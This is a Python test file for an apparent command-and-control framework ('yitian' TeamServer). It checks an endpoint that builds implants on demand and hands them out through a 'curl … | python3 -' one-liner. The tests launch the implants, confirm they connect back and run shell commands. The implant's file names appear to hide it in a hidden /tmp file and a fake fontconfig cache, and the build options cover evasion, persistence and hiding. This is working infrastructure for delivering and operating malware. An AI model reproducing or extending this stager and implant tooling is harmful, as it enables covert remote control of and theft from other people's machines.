# -*- coding: utf-8 -*-
"""一行命令现构建：token 语义、真实 Linux 载线上线、失败/断连回滚、并发。"""
import json
import os
import shutil
import signal
import socket
import sqlite3
import struct
import subprocess
import sys
import tempfile
import threading
import time
import urllib.error
import urllib.request

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, ROOT)

from yitian.common.config import Config  # noqa: E402
from yitian.server import bootstrap as yj_bootstrap  # noqa: E402
from yitian.server.api import OperatorAPI  # noqa: E402
from yitian.server.core import TeamServer  # noqa: E402
from yitian.server.listeners import TcpListener  # noqa: E402

ok = True
failures = []


def chk(name, cond, extra=""):
    global ok
    ok = ok and bool(cond)
    if not cond:
        failures.append(name)
    print(("PASS " if cond else "FAIL ") + name + (("  " + str(extra)) if not cond else ""))


def free_port():
    s = socket.socket()
    s.bind(("127.0.0.1", 0))
    p = s.getsockname()[1]
    s.close()
    return p


def wait_for(fn, timeout=15, interval=0.1):
    end = time.time() + timeout
    while time.time() < end:
        try:
            v = fn()
            if v:
                return v
        except Exception:
            pass
        time.sleep(interval)
    return None


TMP = tempfile.mkdtemp(prefix="yjboot_")
TCP_PORT = free_port()
API_PORT = free_port()
TOKEN = "BOOTSTRAP_TOKEN_0123456789abcdefghijklmnopqrstuvwxyz"
cfg = Config(os.path.join(TMP, "s.json"))
cfg.data.update({
    "db_path": os.path.join(TMP, "t.db"), "loot_dir": os.path.join(TMP, "loot"),
    "tcp_port": TCP_PORT, "api_port": API_PORT, "api_host": "127.0.0.1",
    "public_host": "http://127.0.0.1:%d" % API_PORT,
    "default_payload_host": "127.0.0.1", "debug": False,
})
cfg.data["api_token"] = TOKEN
cfg.save()
srv = TeamServer(cfg)
import asyncio  # noqa: E402
loop = asyncio.new_event_loop()
tl = TcpListener(srv, "127.0.0.1", TCP_PORT)
loop.create_task(tl.start())
loop_thread = threading.Thread(target=loop.run_forever, daemon=True)
loop_thread.start()
api = OperatorAPI(srv)
api.start()
time.sleep(0.5)
BASE = "http://127.0.0.1:%d" % API_PORT
PROCS = []
EXE_NAMES = []
SPAWNED_PIDS = []
CREATED_BUILD_IDS = []
orig_build_once = yj_bootstrap.build_once


def request(method, path, body=None, token=TOKEN, timeout=30):
    data = None
    headers = {}
    if body is not None:
        data = json.dumps(body).encode("utf-8")
        headers["Content-Type"] = "application/json"
    if token:
        headers["Authorization"] = "Bearer " + token
    r = urllib.request.Request(BASE + path, data=data, headers=headers, method=method)
    try:
        with urllib.request.urlopen(r, timeout=timeout) as resp:
            return resp.status, dict(resp.headers), resp.read()
    except urllib.error.HTTPError as e:
        return e.code, dict(e.headers), e.read()


def jreq(method, path, body=None, token=TOKEN, timeout=30):
    st, hd, raw = request(method, path, body, token, timeout=timeout)
    try:
        return st, hd, json.loads(raw.decode("utf-8"))
    except Exception:
        return st, hd, raw


def get_url(url, timeout=60):
    try:
        with urllib.request.urlopen(url, timeout=timeout) as r:
            return r.status, dict(r.headers), r.read()
    except urllib.error.HTTPError as e:
        return e.code, dict(e.headers), e.read()


def launch_payload(blob, name):
    fp = os.path.join(TMP, name + (".exe" if os.name == "nt" else ".py"))
    with open(fp, "wb") as fh:
        fh.write(blob)
    env = dict(os.environ)
    env["YJ_NO_LOCK"] = "1"
    cmd = [fp] if os.name == "nt" else [sys.executable, fp]
    if os.name == "nt":
        EXE_NAMES.append(os.path.basename(fp))
    p = subprocess.Popen(cmd, env=env,
                         stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    PROCS.append(p)
    return p


def wait_payload(p, build_id=None, timeout=30):
    end = time.time() + timeout
    while time.time() < end:
        if os.name == "nt" and p.poll() is not None:
            return None
        for s in srv.registry.all():
            if not (s.alive and s.hostname):
                continue
            if build_id:
                if s.build_id == build_id:
                    SPAWNED_PIDS.append(s.pid)
                    return s
            elif s.pid == p.pid:
                SPAWNED_PIDS.append(s.pid)
                return s
        time.sleep(0.2)
    return None


def launch_and_wait(blob, build_id, prefix):
    # Windows 上刚释放的 exe 偶尔被杀软扫描占用/延迟启动；快速失败时重试一次。
    for attempt in range(2 if os.name == "nt" else 1):
        p = launch_payload(blob, prefix + ("" if attempt == 0 else "_retry"))
        s = wait_payload(p, build_id, timeout=45)
        if s:
            return s
    return None


BASE_SPEC = {
    "name": "boot1", "lang": "linux", "host": "127.0.0.1", "port": TCP_PORT,
    "transport": "tcp", "mode": "session", "sleep": 1, "jitter": 0,
    "debug": False, "autopersist": False, "autohide": False,
}


def live_spec(name):
    if os.name == "nt":
        return {
            "name": name, "lang": "cs", "host": "127.0.0.1", "port": TCP_PORT,
            "transport": "tcp", "mode": "session", "sleep": 1, "jitter": 0,
            "debug": False, "autopersist": False, "autohide": False,
            "evasion": False, "auto_ops": False, "pack": False, "console": False,
        }
    sp = dict(BASE_SPEC)
    sp["name"] = name
    return sp

try:
    # 反代域名优先：未配 public_host 时从 Host/X-Forwarded-Proto 推断。
    _old_pub = cfg.data.get("public_host")
    cfg.data["public_host"] = ""
    class _FH:
        headers = {"Host": "c2.example.com", "X-Forwarded-Proto": "https"}
    chk("URL 优先跟随访问域名而不是服务器 IP",
        api._public_base(_FH()) == "https://c2.example.com", api._public_base(_FH()))
    cfg.data["public_host"] = _old_pub

    # 1) 创建模板：不构建、不落盘
    st, hd, j = jreq("POST", "/api/bootstrap", BASE_SPEC)
    chk("POST /api/bootstrap 返回 200", st == 200, j)
    st_dup, _, j_dup = jreq("POST", "/api/bootstrap", BASE_SPEC)
    chk("同 spec 重复请求复用同一固定命令（幂等）",
        st_dup == 200 and j_dup.get("token") == j.get("token")
        and len(srv.store.bootstrap_list()) == 1, j_dup)
    tok1 = j.get("token", "")
    url1 = j.get("url", "")
    chk("url 指向 /b/ 且默认不限次数", url1 == BASE + "/b/" + tok1 and j.get("uses") == 0 and j.get("share_uses") == 0, j)
    chk("默认长期有效不过期", j.get("ttl") == 0 and j.get("share_ttl") == 0 and j.get("expires_at") == 0 and j.get("permanent") is True, j)
    chk("Linux 一行命令模板", j.get("oneliner") == "curl -fsSL %s | python3 -" % url1, j.get("oneliner"))
    chk("落盘版命令模板", "/tmp/.fcc.py" in (j.get("oneliner_save") or ""), j.get("oneliner_save"))
    pdir = os.path.join(TMP, "payloads")
    before_files = os.listdir(pdir) if os.path.isdir(pdir) else []
    chk("POST 阶段没有生成载荷", not any(n.startswith("boot1") for n in before_files), before_files)
    chk("POST 阶段 builds 表未新增", len(srv.store.list_builds()) == 0, srv.store.list_builds())

    # 2) GET 现构建 → 流式发送 → 产物删除、build 记录保留
    st, hd, blob = get_url(url1)
    chk("GET /b/<token> 返回 200", st == 200 and len(blob) > 10240, (st, len(blob)))
    cd = hd.get("Content-Disposition", "")
    chk("下载名使用模板原名 boot1.py", "boot1.py" in cd, cd)
    chk("响应头不含服务器绝对路径", TMP not in " ".join("%s:%s" % kv for kv in hd.items()), hd)
    builds = srv.store.list_builds()
    chk("builds 表新增一条", len(builds) == 1 and srv.store.get_build(builds[0]["id"]), builds)
    built_name = builds[0]["name"] if builds else ""
    chk("产物名唯一带随机后缀", built_name.startswith("boot1_") and len(built_name) == len("boot1_") + 8, built_name)
    built_path = os.path.join(pdir, built_name + ".py")
    chk("发送成功后删除 payloads 产物", not os.path.exists(built_path), built_path)
    shares_dir = os.path.join(TMP, "shares")
    chk("新流程不产生 shares 副本", not os.path.isdir(shares_dir) or not os.listdir(shares_dir))
    chk("注册的 build_id 为新随机值", len(builds[0]["id"]) == 32, builds[0]["id"] if builds else "")
    # 新语义：同一个 token 可一直重复使用，每次都是全新 build_id 且产物同样删除。
    ids_before_reuse = {b["id"] for b in builds}
    st2, _, blob_again = get_url(url1)
    builds_after_reuse = srv.store.list_builds()
    new_reuse = [b for b in builds_after_reuse if b["id"] not in ids_before_reuse]
    chk("长期 token 可再次使用（同一链接 200）", st2 == 200 and len(blob_again) > 10240, (st2, len(blob_again)))
    chk("再次使用生成新 build_id 且删除新产物",
        len(new_reuse) == 1 and not os.path.exists(os.path.join(pdir, new_reuse[0]["name"] + ".py")),
        new_reuse)
    # 固定一行命令复用于热更新：现构建沿用旧 build_id，不产生新 build 记录
    reuse_spec = dict(BASE_SPEC)
    reuse_spec.update({"name": "boot_reuse", "reuse_build": builds[0]["id"]})
    st_rq, _, jr = jreq("POST", "/api/bootstrap", reuse_spec)
    chk("bootstrap 接受存在的 reuse_build", st_rq == 200 and bool(jr.get("url")), jr)
    st_bad, _, jbad = jreq("POST", "/api/bootstrap",
                           dict(BASE_SPEC, name="boot_bad", reuse_build="no-such-build"))
    chk("bootstrap 拒绝不存在的 reuse_build", st_bad == 400 and "reuse_build" in str(jbad),
        (st_bad, jbad))
    ids_b4 = {b["id"] for b in srv.store.list_builds()}
    st_r, _, blob_r = get_url(jr.get("url", ""))
    ids_after = {b["id"] for b in srv.store.list_builds()}
    chk("固定一行命令现构建沿用同 build 身份",
        st_r == 200 and len(blob_r) > 10240 and ids_after == ids_b4,
        (st_r, len(blob_r), ids_after - ids_b4))

    # 真正跑上线：Windows 用现构建 C# exe，Linux 用现构建 .py（CI 两平台都覆盖）。
    st, _, live = jreq("POST", "/api/bootstrap", live_spec("live1"), timeout=30)
    before_ids = {b["id"] for b in srv.store.list_builds()}
    st, _, live_blob = get_url(live.get("url", ""), timeout=90)
    chk("平台原生载荷现构建下载成功", st == 200 and len(live_blob) > 10240, (st, len(live_blob)))
    new_ids = [b["id"] for b in srv.store.list_builds() if b["id"] not in before_ids]
    live_bid = new_ids[0] if new_ids else ""
    if live_bid:
        CREATED_BUILD_IDS.append(live_bid)
    s1 = launch_and_wait(live_blob, live_bid, "recv1")
    chk("现构建载荷可上线（%s）" % ("C#" if os.name == "nt" else "Linux"), bool(s1), "未上线")
    if s1:
        tid = srv.task(s1.id, "shell", {"cmd": "echo F11_BOOTSTRAP_OK"})
        def task_done():
            t = srv.store.get_task(tid)
            return t if t and t.get("status") in (2, 3) else None
        t = wait_for(task_done, 10, 0.1)
        out = (t or {}).get("output") or b""
        if isinstance(out, bytes):
            out = out.decode("utf-8", "replace")
        chk("现构建载荷执行 shell", "F11_BOOTSTRAP_OK" in out, out[:160])
    row1 = srv.store.bootstrap_get(tok1)
    chk("长期 token 计数为无限且占用已释放",
        row1 and row1["left"] == -1 and row1["exp"] == 0 and row1["in_flight"] == 0, row1)

    # 3) 并发两个 GET 同 token：一个 200，一个 409，只构建一次
    con_spec = live_spec("boot2")
    con_spec["ttl"] = 60
    con_spec["uses"] = 1
    st, _, con = jreq("POST", "/api/bootstrap", con_spec)
    tok2 = con.get("token", "")
    started = threading.Event()
    release = threading.Event()
    def slow_build(srv_, row):
        started.set()
        if not release.wait(15):
            raise RuntimeError("test gate timeout")
        return orig_build_once(srv_, row)
    yj_bootstrap.build_once = slow_build
    results = {}
    def first_get():
        results["first"] = get_url(con["url"], timeout=60)
    th = threading.Thread(target=first_get, daemon=True)
    before_count = len(srv.store.list_builds())
    before_ids2 = {b["id"] for b in srv.store.list_builds()}
    th.start()
    chk("首个 GET 进入构建", started.wait(5))
    st409, hd409, body409 = get_url(con["url"])
    chk("并发第二 GET -> 409 + Retry-After", st409 == 409 and hd409.get("Retry-After") == "2", (st409, hd409.get("Retry-After"), body409[:80]))
    release.set()
    th.join(timeout=30)
    yj_bootstrap.build_once = orig_build_once
    st200, _, blob2 = results.get("first", (0, {}, b""))
    chk("并发首个 GET 最终 200", st200 == 200 and len(blob2) > 10240, (st200, len(blob2)))
    chk("并发只构建一次", len(srv.store.list_builds()) == before_count + 1, len(srv.store.list_builds()) - before_count)
    new_ids2 = [b["id"] for b in srv.store.list_builds() if b["id"] not in before_ids2]
    bid2 = new_ids2[0] if new_ids2 else ""
    if bid2:
        CREATED_BUILD_IDS.append(bid2)
    row2 = wait_for(lambda: (lambda r: r if r and r["left"] == -1 and r["in_flight"] == 0 else None)(
        srv.store.bootstrap_get(tok2)), 5, 0.05)
    chk("旧客户端传 ttl/uses 也不限制（永久+无限）",
        row2 and row2["exp"] == 0 and row2["left"] == -1 and row2["in_flight"] == 0, row2)
    if blob2:
        chk("第二份独立构建也可上线", bool(launch_and_wait(blob2, bid2, "recv2")), "未上线")

    # 4) 构建失败：5xx、次数回滚、可修好重试；输出不泄露异常路径
    fail_spec = dict(BASE_SPEC)
    fail_spec["name"] = "boot3"
    st, _, fail = jreq("POST", "/api/bootstrap", fail_spec)
    tok3 = fail.get("token", "")
    def boom(srv_, row):
        raise RuntimeError("simulated build failure at C:\\secret\\server\\path")
    yj_bootstrap.build_once = boom
    st, _, txt = get_url(fail["url"])
    yj_bootstrap.build_once = orig_build_once
    chk("构建失败返回 5xx 纯文本", 500 <= st < 600 and "simulated" not in txt.decode("utf-8", "replace") and "secret" not in txt.decode("utf-8", "replace"), (st, txt[:120]))
    row = wait_for(lambda: (lambda r: r if r and r["left"] == -1 and r["in_flight"] == 0 else None)(
        srv.store.bootstrap_get(tok3)), 5, 0.05)
    chk("构建失败后长期 token 仍可重试", row and row["left"] == -1 and row["in_flight"] == 0, row)
    st, _, blob3 = get_url(fail["url"])
    chk("失败后同 token 可重试成功", st == 200 and len(blob3) > 10240, (st, len(blob3)))

    # 5) 客户端中途断开：删除产物、回滚次数，可重试
    drop_spec = dict(BASE_SPEC)
    drop_spec["name"] = "boot4"
    st, _, drop = jreq("POST", "/api/bootstrap", drop_spec)
    tok4 = drop.get("token", "")
    fake_path = os.path.join(TMP, "big_fake_payload.py")
    with open(fake_path, "wb") as fh:
        fh.truncate(32 * 1024 * 1024)
    def fake_big(srv_, row):
        return {"path": fake_path, "name": "boot4_fake", "build_id": "0" * 32, "size": 32 * 1024 * 1024}
    yj_bootstrap.build_once = fake_big
    raw_sock = socket.create_connection(("127.0.0.1", API_PORT), timeout=10)
    path4 = drop["url"].split("/b/", 1)[1]
    raw_sock.sendall(("GET /b/%s HTTP/1.1\r\nHost: 127.0.0.1\r\nConnection: close\r\n\r\n" % path4).encode("ascii"))
    raw_sock.recv(1024)
    # Winsock 的 linger 是两个 u_short；POSIX struct linger 是两个 int。
    raw_sock.setsockopt(socket.SOL_SOCKET, socket.SO_LINGER,
                        struct.pack("hh" if os.name == "nt" else "ii", 1, 0))
    raw_sock.close()
    deleted = wait_for(lambda: not os.path.exists(fake_path), 8, 0.1)
    row4 = wait_for(lambda: (lambda r: r if r and r["in_flight"] == 0 else None)(srv.store.bootstrap_get(tok4)), 8, 0.1)
    yj_bootstrap.build_once = orig_build_once
    chk("客户端断开后删除产物", bool(deleted), fake_path)
    chk("客户端断开后长期 token 仍可用", bool(row4) and row4["left"] == -1 and row4["in_flight"] == 0, row4)
    if deleted:
        st, _, blob4 = get_url(drop["url"])
        chk("断连后同 token 可重试成功", st == 200 and len(blob4) > 10240, (st, len(blob4)))

    # 6) 失效/伪造/撤销/鉴权
    st, _, _ = get_url(BASE + "/b/not-a-real-token")
    chk("伪造 token -> 404", st == 404, st)
    exp_spec = dict(BASE_SPEC)
    exp_spec["name"] = "boot5"
    st, _, expj = jreq("POST", "/api/bootstrap", exp_spec)
    con = sqlite3.connect(cfg.data["db_path"])
    con.execute("UPDATE bootstrap_tokens SET exp=1 WHERE token=?", (expj["token"],))
    con.commit()
    con.close()
    st, _, _ = get_url(expj["url"])
    chk("过期 token -> 410", st == 410, st)
    rev_spec = dict(BASE_SPEC)
    rev_spec["name"] = "boot6"
    st, _, revj = jreq("POST", "/api/bootstrap", rev_spec)
    st, _, revdel = jreq("DELETE", "/api/bootstrap/" + revj["token"])
    chk("DELETE 撤销 token", st == 200 and revdel.get("ok") is True, (st, revdel))
    st, _, _ = get_url(revj["url"])
    chk("撤销后 GET -> 404", st == 404, st)
    st, _hd, lst = jreq("GET", "/api/bootstrap")
    chk("GET /api/bootstrap 列表可管理",
        st == 200 and isinstance(lst, dict) and len(lst.get("tokens", [])) >= 1, (st, lst))
    st, _, _ = jreq("POST", "/api/bootstrap", BASE_SPEC, token="")
    chk("无管理 token 不能创建 bootstrap", st == 401, st)
    st, _, bad = jreq("POST", "/api/bootstrap", {"lang": "bogus", "host": "127.0.0.1"})
    chk("非法 lang 拒绝 400", st == 400 and "error" in bad, (st, bad))
    st, _, _ = request("HEAD", "/b/" + tok1)
    chk("/b/ 仅支持 GET（HEAD -> 405）", st == 405, st)
    # 历史有限 token 在服务启动迁移时统一转为永久无限，旧链接继续可用。
    con = sqlite3.connect(cfg.data["db_path"])
    con.execute("INSERT INTO bootstrap_tokens "
                "(token,spec,lang,name,created,exp,left,in_flight) "
                "VALUES (?,?,?,?,?,?,?,?)",
                ("legacy_probe_token", '{"name":"legacy"}', "cs", "legacy",
                 1, 2, 1, 1))
    con.commit()
    con.close()
    from yitian.server.store import Store  # noqa: E402
    Store(cfg.data["db_path"])
    leg = srv.store.bootstrap_get("legacy_probe_token")
    chk("启动迁移把历史限时 token 改为永久无限并释放占用",
        leg and leg["exp"] == 0 and leg["left"] == -1 and leg["in_flight"] == 0, leg)

    # 7) 直接构建与 /api/share 的一行命令均改为 /b/；旧 /dl 普通分享仍可用
    direct = dict(BASE_SPEC)
    direct["name"] = "direct1"
    st, _, built = jreq("POST", "/api/builds", direct, timeout=60)
    chk("POST /api/builds 仍可直接构建", st == 200 and os.path.isfile(built.get("path", "")), (st, str(built)[:120]))
    one = built.get("oneliner", "")
    chk("构建结果 oneliner 指向 /b/ 而非 /dl/ 且长期无限",
        "/b/" in one and "/dl/" not in one and built.get("share_uses") == 0
        and built.get("share_ttl") == 0, one)
    st, _, shared = jreq("POST", "/api/share", {"name": "direct1", "ttl": 300, "uses": 2})
    chk("/api/share 一行命令也指向 /b/ 且忽略旧次数参数",
        st == 200 and "/b/" in shared.get("oneliner", "") and "/dl/" not in shared.get("oneliner", "")
        and shared.get("share_uses") == 0 and shared.get("share_ttl") == 0,
        (st, shared.get("oneliner"), shared.get("share_uses")))
    st, _, shareblob = get_url(shared.get("download_url", ""))
    chk("/api/share 生成的 /b/ 链接可现构建下载", st == 200 and len(shareblob) > 10240, (st, len(shareblob)))
    fp_direct = built.get("path", "")
    share_tok, _ttl = api.make_share(fp_direct, ttl=60, uses=1)
    st, _, oldblob = get_url(BASE + "/dl/" + share_tok)
    chk("旧 /dl 普通分享仍可下载", st == 200 and oldblob == open(fp_direct, "rb").read(), st)
    st, _, _ = get_url(BASE + "/dl/" + share_tok)
    chk("旧 /dl 票据用尽仍 404", st == 404, st)

    # 8) 控制台入口/JS 静态接线
    js = open(os.path.join(ROOT, "yitian", "server", "console-build.js"), encoding="utf-8").read()
    html = open(os.path.join(ROOT, "yitian", "server", "console.html"), encoding="utf-8").read()
    bootjs = open(os.path.join(ROOT, "yitian", "server", "console-boot.js"), encoding="utf-8").read()
    chk("控制台固定显示一行命令且不再有独立生成按钮",
        'id="b-fixed-oneliner"' in html and 'id="bootstrap"' not in html
        and "refreshFixedOneliner" in js and "/api/bootstrap" in js
        and "scheduleFixedOneliner" in bootjs and "doBootstrap" not in js
        and "落盘版" not in html and "b-fixed-cert" not in js
        and "oneLinerHtml" not in js)
finally:
    yj_bootstrap.build_once = orig_build_once
    for p in PROCS:
        try:
            if p.poll() is None:
                p.kill()
                p.wait(timeout=3)
        except Exception:
            pass
    if os.name == "nt":
        for nm in set(EXE_NAMES):
            try:
                subprocess.run(["taskkill", "/F", "/T", "/IM", nm],
                               stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
                               timeout=10)
            except Exception:
                pass
    else:
        for pid in set(SPAWNED_PIDS):
            try:
                os.kill(pid, signal.SIGKILL)
            except Exception:
                pass
        cache = os.path.expanduser("~/.cache/fontconfig")
        for bid in set(CREATED_BUILD_IDS):
            try:
                os.remove(os.path.join(cache, ".fc-cache-%s.pyz" % bid[:10]))
            except Exception:
                pass
    try:
        api.stop()
    except Exception:
        pass
    try:
        tl.stop()
    except Exception:
        pass
    try:
        loop.call_soon_threadsafe(loop.stop)
    except Exception:
        pass
    try:
        loop_thread.join(timeout=2)
        pending = asyncio.all_tasks(loop)
        for t in pending:
            t.cancel()
        if pending:
            loop.run_until_complete(asyncio.gather(*pending, return_exceptions=True))
        loop.close()
    except Exception:
        pass
    shutil.rmtree(TMP, ignore_errors=True)

print("\nRESULT:", "ALL PASS" if ok else "FAILURES " + repr(failures))
sys.exit(0 if ok else 1)
